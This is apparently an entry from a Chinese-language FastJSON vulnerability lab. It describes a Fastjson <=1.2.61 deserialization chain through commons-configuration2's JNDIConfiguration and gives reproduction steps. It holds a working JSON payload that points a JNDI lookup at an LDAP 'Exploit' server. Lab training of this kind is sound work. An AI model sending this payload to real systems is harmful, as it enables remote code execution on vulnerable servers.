---
id: v161-commons-config2-jndi
title: Commons-Configuration2 JNDIConfiguration (<=1.2.61)
category: FastJSON 1.2.60~1.2.67 特定链
navLabel: 1.2.61 JNDIConfiguration2
navOrder: 13
learnOrder: 21
difficulty: 入门
affected: 原始场景
scenario: v161-commons-config2-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: 文档中对应 Fastjson <=1.2.61。需要 commons-configuration2 2.8.0 且开启 AutoType。
source: 1.0.0
versions: 1.2.61~1.2.62
---

# Commons-Configuration2 JNDIConfiguration (<=1.2.61)

## 概述
文档中对应 Fastjson <=1.2.61。需要 commons-configuration2 2.8.0 且开启 AutoType。

## 场景信息
- 版本：<=1.2.61
- 依赖：commons-configuration2:2.8.0
- 方式：JNDI

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type": "org.apache.commons.configuration2.JNDIConfiguration",
  "prefix": "ldap://127.0.0.1:1389/Exploit"
}
```

## 说明
本篇由 1.0.0 原项目场景「Commons-Configuration2 JNDIConfiguration (<=1.2.61)」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v161-commons-config2-jndi`
- 默认端点：`/api/parse`
